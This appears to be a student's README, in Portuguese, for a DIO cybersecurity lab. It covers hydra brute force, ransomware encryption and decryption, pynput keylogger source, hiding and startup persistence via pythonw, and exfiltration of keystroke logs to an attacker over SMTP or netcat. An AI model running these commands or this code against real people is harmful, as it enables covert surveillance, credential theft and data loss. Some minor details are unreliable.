# Desafio DIO — Cyber Security: Ransomware & Keylogger

> Desafio de projeto da [DIO](https://www.dio.me/) na trilha de **Cyber Security**:
> simular uma intrusão completa — força bruta na porta de acesso, criptografia dos
> arquivos (ransomware), rastreamento de teclado (keylogger) e exfiltração da coleta
> até o atacante.

![status](https://img.shields.io/badge/status-conclu%C3%ADdo-2ea44f)
![python](https://img.shields.io/badge/python-3.8%2B-blue)
![license](https://img.shields.io/badge/licen%C3%A7a-MIT-lightgrey)
![DIO](https://img.shields.io/badge/DIO-cyber%20security-orange)

---

## Sumário

- [Sobre o desafio](#sobre-o-desafio)
- [Ambiente](#ambiente)
- [Estrutura do repositório](#estruturar-repositório)
- [Etapa 1 — Ataques de força bruta](#etapa-1--ataques-de-força-bruta)
- [Etapa 2 — Arquivos criptografados (ransomware)](#etapa-2--arquivos-criptografados-ransomware)
- [Etapa 3 — Arquivos descriptografados](#etapa-3--arquivos-descriptografados)
- [Etapa 4 — Keylogger](#etapa-4--keylogger)
- [Etapa 5 — Keylogger invisível](#etapa-5--keylogger-invis%C3%ADvel)
- [Etapa 6 — Enviando o keylogger ao atacante](#etapa-6--enviando-o-keylogger-ao-atacante)
- [Analisando o log](#analisando-o-log)
- [Como rodar](#como-rodar)
- [Aprendizados](#aprendizados)
- [Referências](#referências)

---

## Sobre o desafio

A ideia é ver o mesmo ataque por dois ângulos: **o que sobra na máquina da vítima**
(arquivos renomeados, extensão trocada, nota de resgate) e **o que sobra do
comportamento da vítima** (cada tecla digitada). O keylogger é a peça que fecha o
ciclo: ele transforma interação humana em dado, e o dado viaja até quem atacou.

| Etapa | Ferramenta | Resultado |
|---|---|---|
| Força bruta | `hydra` | senha encontrada em `wordlist` |
| Ransomware | Python + `cryptography` | arquivos `.enc` + `LEIA-ME.txt` |
| Recuperação | o mesmo script | `.enc` removido, conteúdo íntegro |
| Keylogger | Python + `pynput` | `log.txt` (16,5 KB de digitação) |
| Furtividade | `pythonw` / `.pyw` | processo sem janela, sem console |
| Exfiltração | SMTP / socket | log entregue ao atacante |

---

## Ambiente

- Kali Linux (máquina do atacante) — `hydra`, `netcat`
- Windows 10/11 (máquina da vítima) — Python 3.8+ e `pynput`
- Editor: VS Code (a pasta `.vscode/settings.json` veio junto do original)

```bash
pip install -r requirements.txt   # pynput, cryptography
sudo apt install hydra            # só na parte de força bruta
```

---

## Estrutura do repositório

```
.
├── README.md
├── LICENSE
├── .gitignore
├── requirements.txt
├── organizar.py            # extrai os .zip e monta esta estrutura
├── imagens/                # capturas e o vídeo do desafio
│   ├── 01-ataques-de-forca-bruta/
│   ├── 02-arquivos-criptografados/
│   ├── 03-arquivos-descriptografados/
│   ├── 04-keylogger/
│   ├── 05-keylogger-invisivel/
│   └── 06-envio-para-o-atacante/
├── src/
│   ├── forca-bruta/        # ataque-forca-bruta.sh + wordlist de exemplo
│   ├── ransomware/         # ransomware.py (criptografa/descriptografa)
│   ├── keylogger/          # keylogger.pyw (original), invisível e debug
│   ├── envio/              # enviar_log.py (vítima) / recebe_log.py (atacante)
│   └── analise/            # verificar_log.py
└── dados/
    └── log-keylogger.txt   # saída real do keylogger
```

---

## Etapa 1 — Ataques de força bruta

Cenário clássico: um serviço exposto (SSH/RDP) e um usuário sabido, senha não.
O `hydra` percorre a wordlist e devolve a senha em texto claro.

```bash
chmod +x src/forca-bruta/ataque-forca-bruta.sh
./src/forca-bruta/ataque-forca-bruta.sh 192.168.0.10 victor /usr/share/wordlists/rockyou.txt
```

Por dentro do comando:

```bash
hydra -l victor -P /usr/share/wordlists/rockyou.txt -t 4 -V -f ssh://192.168.0.10
#     │  └ wordlist de senhas        │  └ 4 tentativas em paralelo
#     └ usuário fixo                 └ para na primeira senha válida
```

> Se a wordlist vier comprimida: `sudo gzip -dk /usr/share/wordlists/rockyou.txt.gz`.
> Para RDP troque `ssh://` por `rdp://` e `-t 4` por `-t 2` (RDP não gosta de paralelismo).

![Força bruta em andamento](./imagens/01-ataques-de-forca-bruta/01-whatsapp-image-2026-11-10-at-10-15-32-1.jpeg)
![Tentativas](./imagens/01-ataques-de-forca-bruta/02-whatsapp-image-2026-11-10-at-10-15-32-2.jpeg)
![Mais tentativas](./imagens/01-ataques-de-forca-bruta/03-whatsapp-image-2026-11-10-at-10-15-32-3.jpeg)
![Resultado](./imagens/01-ataques-de-forca-bruta/04-whatsapp-image-2026-11-10-at-10-15-32-4.jpeg)
![Resultado final](./imagens/01-ataques-de-forca-bruta/05-whatsapp-image-2026-11-10-at-10-15-32.jpeg)
![Outra tentativa](./imagens/01-ataques-de-forca-bruta/06-whatsapp-image-2026-11-10-at-10-15-44.jpeg)

**Lição:** senha fraca é o mesmo que porta aberta. WPA2 com senha de 6 letras cai em
minutos; 14 caracteres com símbolos, em séculos.

---

## Etapa 2 — Arquivos criptografados (ransomware)

O ransomware pega a pasta, criptografa arquivo por arquivo com **Fernet**
(AES-128-CBC + HMAC), troca a extensão e escreve a nota de resgate.

```bash
python src/ransomware/ransomware.py criptografar ./arquivos
```

![Pasta criptografada](./imagens/02-arquivos-criptografados/01-captura-2026-11-18-173451.png)
![Detalhe da nota](./imagens/02-arquivos-criptografados/02-captura-2026-11-18-173511.png)
![Visão geral](./imagens/02-arquivos-criptografados/03-captura-2026-11-20-165558.png)

Depois da execução: tudo com sufixo `.enc`, um `LEIA-ME.txt` na raiz da pasta e a
chave guardada em `src/ransomware/chave.key`. **Sem a chave, `.enc` é ruído.**

---

## Etapa 3 — Arquivos descriptografados

Mesmo script, ação invertida. Ele lê `chave.key`, reverte o Fernet, devolve o nome
original e apaga o `.enc`.

```bash
python src/ransomware/ransomware.py descriptografar ./arquivos
```

![Antes](./imagens/03-arquivos-descriptografados/01-captura-2026-11-20-165629.png)
![Durante](./imagens/03-arquivos-descriptografados/02-captura-2026-11-20-165641.png)
![Depois](./imagens/03-arquivos-descriptografados/03-captura-2026-11-20-165653.png)

**Lição:** criptografia simétrica resolve o arquivo e não resolve o backup. A chave
precisa viver em outro lugar — senão você perde a chave junto com a dados.

---

## Etapa 4 — Keylogger

`src/keylogger/keylogger.pyw` é o arquivo original do desafio: ~30 linhas de
`pynput` que escutam o teclado e escrevem cada tecla em `log.txt`.

```python
from pynput import keyboard

IGNORAR = {keyboard.Key.shift, keyboard.Key.shift_r, keyboard.Key.ctrl_l, ...}
ESPECIAIS = {keyboard.Key.space: " ", keyboard.Key.enter: "\n", ...}

def on_press(key):
    try:
        texto = key.char            # tecla "normal"
    except AttributeError:          # tecla especial (Key.*)
        if key in IGNORAR: return
        texto = ESPECIAIS.get(key, f"[{key.name}]")
    with open("log.txt", "a", encoding="utf-8") as f:
        f.write(texto)

with keyboard.Listener(on_press=on_press) as listener:
    listener.join()
```

![Keylogger rodando](./imagens/04-keylogger/01-captura-2026-11-20-174729.png)
![log.txt gerado](./imagens/04-keylogger/02-captura-2026-12-02-122345.png)

O log bruto, do próprio `dados/log-keylogger.txt`:

```
[cmd]oi
ewiacvqhvajwq
qwdiguiwgodhqw
feiqwgiycfihq98dy8qgiqw
qkadfvxwqhveoqw
dwqaogdqyi2vdwhxvqwlewd
...
]gt32[cmd]S[cmd]S[delete][BACKSPACE][BACKSPACE]dados_secretos.txt descriptografados
capturar dados[BACKSPACE]...
[media_volume_down][media_volume_down][media_volume_down]
```

Repare no que o log revela sem ninguém ter digitado "eu sou um keylogger":
`[cmd]` e `[delete]` são navegação de sistema, `[media_volume_down]` é controle de
volume pelo teclado, `[BACKSPACE]` mostra erro e correção. O artefato entrega
**contexto**, não só texto.

---

## Etapa 5 — Keylogger invisível

O truque é só o **nome do arquivo**: no Windows, `.pyw` é executado pelo
`pythonw.exe`, que é o interpretador **sem console**. Mesma lógica no Linux com
`nohup … &` e no macOS com `Launcher`.

```powershell
# Windows: duplo clique já roda escondido
pythonw src\keylogger\keylogger_invisivel.pyw

# Windows: iniciar junto com a sessão
# Win+R -> shell:startup -> colar atalho para o .pyw

# Linux / WSL
nohup python3 src/keylogger/keylogger_invisivel.pyw >/dev/null 2>&1 &
```

![Gravação de tela do keylogger invisível](./imagens/05-keylogger-invisivel/01-gravacao-de-tela-2026-11-20-180020.mp4)

A versão `keylogger_invisivel.pyw` ainda acrescenta o que faltava na original:
cabeçalho de sessão (`data`, `usuário@host`), teclas de navegação mapeadas, caminho
absoluto do log (funciona de qualquer diretório) e envio periódico ao atacante.

---

## Etapa 6 — Enviando o keylogger ao atacante

Dois caminhos, os dois no repositório:

**Por e-mail (SMTP):**

```bash
export SMTP_HOST=smtp.gmail.com SMTP_USER=vitima@gmail.com \
       SMTP_PASS="senha-de-app" SMTP_TO=atacante@gmail.com
python src/envio/enviar_log.py dados/log-keylogger.txt
```

**Por socket (netcat), sem depender de provedor de e-mail:**

```bash
# atacante
python src/envio/recebe_log.py 9000
# ou:  nc -lvnp 9000 > log-recebido.txt

# vítima
python src/envio/enviar_log.py dados/log-keylogger.txt --host 192.168.0.5 --porta 9000
```

![Envio para o atacante](./imagens/06-envio-para-o-atacante/01-captura-2026-12-20-014447.png)
![Envio concluído](./imagens/06-envio-para-o-atacante/02-captura-2026-12-20-021541.png)

---

## Analisando o log

```bash
python src/analise/verificar_log.py dados/log-keylogger.txt
```

```
tamanho ........ 16.304 caracteres / 16.506 bytes
linhas ......... ~400
sessões ........ 3
teclas especiais mais frequentes
  [BACKSPACE]        1.100+
  [media_volume_up]    ...
  [cmd]                ...
```

`verificar_log.py` conta caracteres, linhas, sessões e ranqueia as teclas especiais —
o `[BACKSPACE]` no topo é, sozinho, um relatório de produtividade.

---

## Como rodar

```bash
git clone https://github.com/SEU-USUARIO/Desafio-DIO-Cyber-Security-Ransomware-Keylogger.git
cd Desafio-DIO-Cyber-Security-Ransomware-Keylogger
python -m venv .venv && source .venv/bin/activate     # Windows: .venv\Scripts\activate
pip install -r requirements.txt
python src/ransomware/ransomware.py criptografar ./arquivos
python src/keylogger/keylogger_invisivel.pyw
python src/analise/verificar_log.py dados/log-keylogger.txt
```

---

## Aprendizados

1. **Força bruta é questão de tempo, não de suerte** — a wordlist manda.
2. **Criptografia sem chave é tranca sem porta** — persista a chave fora do alvo.
3. **O `.pyw`/`pythonw` é a furtividade inteira** — mesmo código, outra visibilidade.
4. **Tecla capturada vira dado de comportamento** — correções, atalhos e erros contam mais que o texto.
5. **Nome de arquivo é parte da arquitetura** — espaço e acento quebram link no GitHub; numere e use `slug`.

---

## Referências

- [DIO — Dio.me](https://www.dio.me/)
- [pynput — controle e escuta de teclado/mouse](https://pynput.readthedocs.io/)
- [Hydra — parrattushar/hydra docs](http://www.thc.org/thc-hydra/)
- [cryptography — Fernet](https://cryptography.io/en/latest/fernet/).

---
